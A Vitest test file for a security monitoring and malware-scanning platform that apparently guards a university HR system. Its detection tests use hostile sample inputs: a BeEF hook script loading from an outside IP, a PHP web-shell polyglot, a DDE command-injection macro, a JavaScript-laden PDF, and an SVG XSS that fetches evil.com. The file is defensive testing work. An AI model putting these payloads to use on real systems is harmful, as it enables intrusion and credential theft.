import { describe, it, expect, beforeAll } from 'vitest';
import { db } from '../src/db/database';
import { REGISTERED_TENANTS } from '../src/config';
import { socEngine } from '../src/soc/soc-engine';
import { zeroTrustDeceptionEngine } from '../src/soc/zero-trust-deception-engine';
import { fileMalwareScanner } from '../src/threat/file-malware-scanner';
import { heuristicEngine } from '../src/threat/heuristic-engine';
import { zeekEngine } from '../src/zeek/zeek-engine';
import { advisorService } from '../src/advisor/advisor-service';
import { pdfReportGenerator, csvReportGenerator } from '../src/reports/pdf-generator';

describe('Full 7-Level Observability & All Subsystems Operational Verification', () => {
  beforeAll(async () => {
    await db.initialize();
    await socEngine.syncFromDatabase();
  });

  it('Level 1: Wireshark DPI & Zeek NSM (connections, notices, EPS metrics, intel & UID timeline)', async () => {
    const connections = await zeekEngine.getConnections({ limit: 50 });
    expect(connections.length).toBeGreaterThan(0);

    const notices = await zeekEngine.getNotices();
    expect(notices.length).toBeGreaterThan(0);

    const epsMetrics = await zeekEngine.getSensorEpsMetrics();
    expect(epsMetrics).toBeDefined();

    const intel = await zeekEngine.getThreatIntelAndHashes();
    expect(intel).toBeDefined();

    // Verify UID Correlation Timeline
    const sampleUid = connections[0].uid;
    const timeline = await zeekEngine.getTimelineByUid(sampleUid);
    expect(timeline.uid).toBe(sampleUid);
  });

  it('Level 2, 3 & 4: Synthetic Endpoint Probes & Database Query Latency Analyzer', async () => {
    const probes = await db.getProbes();
    expect(probes.length).toBeGreaterThan(0);

    const queryMetrics = await db.getQueryMetrics(undefined, 20);
    expect(Array.isArray(queryMetrics)).toBe(true);
  });

  it('Level 5: Multi-Tenant Connected Systems & Overview Telemetry', async () => {
    const tenants = Object.values(REGISTERED_TENANTS);
    expect(tenants.length).toBeGreaterThan(0);
    const nounHrms = tenants.find((t) => t.systemId === 'NOUN-HRMS');
    expect(nounHrms).toBeDefined();

    const overview = await db.getSystemHealthOverview();
    expect(overview.healthScore).toBeGreaterThanOrEqual(0);
    expect(overview.timestampWat).toContain('WAT');
  });

  it('Level 6: Anti-BeEF Browser Hook & Anti-SET Social Engineering Detection', () => {
    // 1. BeEF Hook script injection detection
    const beefEval = heuristicEngine.evaluate({
      method: 'POST',
      path: '/api/v1/staff/profile/bio',
      payload: `<script src="http://185.220.101.44:3000/hook.js"></script>`,
      userAgent: 'Mozilla/5.0',
      clientIp: '185.220.101.44',
    });
    expect(beefEval.detected).toBe(true);
    expect(beefEval.incidentType).toBe('BEEF_BROWSER_HOOK');
    expect(beefEval.severity).toBe('CRITICAL');

    // 2. BeEF Pretty Theft overlay detection
    const prettyTheftEval = heuristicEngine.evaluate({
      method: 'POST',
      path: '/api/v1/soc/csp-report',
      payload: `module=pretty_theft&BEEFHOOK=8f92a1c4b7e2091d3a55`,
      clientIp: '194.26.29.145',
    });
    expect(prettyTheftEval.detected).toBe(true);
    expect(prettyTheftEval.incidentType).toBe('BEEF_BROWSER_HOOK');

    // 3. SET Credential Harvester & Site Cloner detection
    const setClonerEval = heuristicEngine.evaluate({
      method: 'GET',
      path: '/login',
      payload: 'X-SET-Site-Cloner: mirror=https://hrms.noun.edu.ng/login',
      userAgent: 'Mozilla/5.0 (compatible; Social-Engineering-Toolkit/8.0.3; SET-Credential-Harvester; HTTrack 3.49)',
      clientIp: '45.154.255.170',
    });
    expect(setClonerEval.detected).toBe(true);
    expect(setClonerEval.incidentType).toBe('SET_SOCIAL_ENGINEERING');

    // 4. SET Lookalike Typosquatted Domain Relay detection
    const setHarvesterEval = heuristicEngine.evaluate({
      method: 'POST',
      path: '/api/v1/auth/login',
      payload: `phish_relay_origin=https://n0un-hrms-portal.com/login&X-SET-Harvester-Relay=true`,
      clientIp: '91.215.85.19',
    });
    expect(setHarvesterEval.detected).toBe(true);
    expect(setHarvesterEval.incidentType).toBe('SET_SOCIAL_ENGINEERING');
    expect(setHarvesterEval.severity).toBe('CRITICAL');

    // 5. Routine UI flags like "--script=vuln" or "Zeek NSM --verbose" MUST NOT trigger SQL comment truncation false positives
    const safeUiEval = heuristicEngine.evaluate({
      method: 'POST',
      path: '/api/v1/audit/track',
      payload: 'Clicked <button> "Surface Audit --script=vuln --open"',
      clientIp: '127.0.0.1',
    });
    expect(safeUiEval.detected).toBe(false);
  });

  it('Level 7: SOAR War Room, Permanent IP Blocklist, Self-Healing Advisor & Forensic Reports', async () => {
    const metrics = socEngine.getSocMetrics();
    expect(metrics).toBeDefined();
    expect(socEngine.getBlocklist().length).toBeGreaterThan(0);
    expect(socEngine.getPlaybooks().length).toBeGreaterThan(0);
    expect(socEngine.getDetectionRules().length).toBeGreaterThan(0);

    // Block and Unblock lifecycle
    const testIp = '203.0.113.199';
    socEngine.blockIp({
      ip: testIp,
      reason: 'Operational Verification Test Block',
      threatClassification: 'Test Threat',
      systemId: 'NOUN-HRMS & THE-WATCH-SOC',
      blockedBy: 'Super Admin Verification',
    });
    expect(socEngine.isIpBlocked(testIp)).toBe(true);

    socEngine.unblockIp(testIp, 'Super Admin Verification');
    expect(socEngine.isIpBlocked(testIp)).toBe(false);

    // Advisor recommendations
    const rules = advisorService.getAllRules();
    expect(rules.length).toBeGreaterThan(0);

    // PDF & CSV generators
    const pdfBuf = await pdfReportGenerator.generatePdf({});
    expect(pdfBuf.toString('utf-8', 0, 5)).toBe('%PDF-');
    const csvStr = await csvReportGenerator.generateCsv();
    expect(csvStr).toContain('IncidentID,SystemID,TimestampWAT');
  });

  it('Active Deception (Honeypots/Canaries), Zero-Trust Geo-Velocity & SHA-256 FIM / DLP Suite', () => {
    const snapshot = zeroTrustDeceptionEngine.getDashboardSnapshot();
    expect(snapshot.traps.length).toBeGreaterThanOrEqual(5);
    expect(snapshot.dlpPolicies.length).toBeGreaterThanOrEqual(3);
    expect(snapshot.fimReport.allIntact).toBe(true);
    expect(snapshot.fimReport.files.length).toBe(6);

    // Haversine Geo-Velocity check (Abuja -> Frankfurt > 4000 km)
    const distKm = zeroTrustDeceptionEngine.calculateHaversineKm(9.0765, 7.3986, 50.1109, 8.6821);
    expect(distKm).toBeGreaterThan(4000);

    // Heuristic WAF evaluation for Honeypot, Zero-Trust Session Hijack, and DLP Mass Exfiltration
    const hpMatch = heuristicEngine.evaluate({
      method: 'GET',
      path: '/.env.production',
      payload: 'CANARY-TOKEN-WATCH-ROOT-ENV-9921',
      clientIp: '185.220.101.88',
    });
    expect(hpMatch.detected).toBe(true);
    expect(hpMatch.incidentType).toBe('HONEYPOT_DECEPTION_TRAP');

    const ztMatch = heuristicEngine.evaluate({
      method: 'POST',
      path: '/api/v1/payroll/approve-batch',
      payload: 'X-Impossible-Travel-Anomaly: geo_velocity_kmh=88420',
      clientIp: '185.220.101.77',
    });
    expect(ztMatch.detected).toBe(true);
    expect(ztMatch.incidentType).toBe('ZERO_TRUST_SESSION_HIJACK');

    const dlpMatch = heuristicEngine.evaluate({
      method: 'POST',
      path: '/api/v1/payroll/export',
      payload: 'export_all_staff_bvn=true&bulk_payroll_dump=1',
      clientIp: '45.154.255.120',
    });
    expect(dlpMatch.detected).toBe(true);
    expect(dlpMatch.incidentType).toBe('DLP_MASS_EXFILTRATION');
  });

  it('Zero-Malicious-Code Pre-Upload Staff Document Malware Scanner (Zero False Positives on Legitimate HR Files)', () => {
    // 1. Clean Word/Adobe/Chrome-exported PDF with benign /OpenAction Fit, /EmbeddedFile font, and IT prose must be ALLOWED
    const cleanWordPdf = fileMalwareScanner.scanBuffer({
      buffer: Buffer.from(
        '%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction [3 0 R /XYZ null 792 0] /Names << /EmbeddedFiles 4 0 R >> >> endobj\n' +
        'Report discussing document.cookie and hook.js security posture for NOUN-HRMS.\n%%EOF'
      ),
      fileName: 'Dr.Bello.2026.noun.com.dossier.pdf',
      mimeType: 'application/pdf',
      uploaderEmail: 'staff@noun.edu.ng',
    });
    expect(cleanWordPdf.allowed).toBe(true);
    expect(cleanWordPdf.verdict).toBe('CLEAN_VERIFIED');
    expect(cleanWordPdf.findings.length).toBe(0);

    // 1b. Clean Word .docx containing normal clickable https:// hyperlink (TargetMode="External") must be ALLOWED
    const cleanDocxWithLink = fileMalwareScanner.scanBuffer({
      buffer: Buffer.concat([
        Buffer.from([0x50, 0x4b, 0x03, 0x04]),
        Buffer.from('<Relationship Id="rId5" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://noun.edu.ng" TargetMode="External"/>'),
      ]),
      fileName: 'NOUN_HRMS_Executive_Progress_Report.docx',
      mimeType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
    });
    expect(cleanDocxWithLink.allowed).toBe(true);
    expect(cleanDocxWithLink.findings.length).toBe(0);

    // 1c. Clean JPEG image saved with .png extension (common WhatsApp/iPhone export) must be ALLOWED
    const renamedBenignImage = fileMalwareScanner.scanBuffer({
      buffer: Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.from('JFIF\x00\x01\x01clean-photo-pixels')]),
      fileName: 'staff_passport_photo.png',
      mimeType: 'image/png',
    });
    expect(renamedBenignImage.allowed).toBe(true);
    expect(renamedBenignImage.findings.length).toBe(0);

    // 2. EICAR virus test file must be BLOCKED
    const eicar = fileMalwareScanner.scanBuffer({
      buffer: Buffer.from('%PDF-1.7\nX5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\n%%EOF'),
      fileName: 'leave_form.pdf',
      mimeType: 'application/pdf',
    });
    expect(eicar.allowed).toBe(false);
    expect(eicar.findings.some((f) => f.code === 'MAL_EICAR_AV_SIGNATURE')).toBe(true);

    // 3. Weaponized PDF with /JavaScript & /OpenAction must be BLOCKED
    const pdfJs = fileMalwareScanner.scanBuffer({
      buffer: Buffer.from('%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj\n%%EOF'),
      fileName: 'promotion.pdf',
      mimeType: 'application/pdf',
    });
    expect(pdfJs.allowed).toBe(false);
    expect(pdfJs.findings.some((f) => f.category === 'PDF_EMBEDDED_SCRIPT')).toBe(true);

    // 4. Office document with VBA Macro / DDE cmd injection must be BLOCKED
    const macroDoc = fileMalwareScanner.scanBuffer({
      buffer: Buffer.concat([
        Buffer.from([0x50, 0x4b, 0x03, 0x04]),
        Buffer.from('word/vbaProject.bin Sub AutoOpen() =CMD|\' /C calc\'!A0'),
      ]),
      fileName: 'payroll.docx',
      mimeType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
    });
    expect(macroDoc.allowed).toBe(false);
    expect(macroDoc.findings.some((f) => f.category === 'OFFICE_MACRO_OR_DDE')).toBe(true);

    // 5. Polyglot PHP web-shell disguised as .php.jpg must be BLOCKED
    const phpPolyglot = fileMalwareScanner.scanBuffer({
      buffer: Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.from('<?php system($_GET["c"]); ?>')]),
      fileName: 'passport.php.jpg',
      mimeType: 'image/jpeg',
    });
    expect(phpPolyglot.allowed).toBe(false);
    expect(phpPolyglot.findings.some((f) => f.code === 'MAL_DOUBLE_EXTENSION_SPOOF')).toBe(true);
    expect(phpPolyglot.findings.some((f) => f.category === 'WEB_SHELL_OR_RCE')).toBe(true);

    // 6. SVG with XSS <script> must be BLOCKED
    const svgXss = fileMalwareScanner.scanBuffer({
      buffer: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)"><script>fetch("https://evil.com")</script></svg>'),
      fileName: 'signature.svg',
      mimeType: 'image/svg+xml',
    });
    expect(svgXss.allowed).toBe(false);
    expect(svgXss.findings.some((f) => f.category === 'XSS_OR_ACTIVE_HTML_SVG')).toBe(true);
  });
});
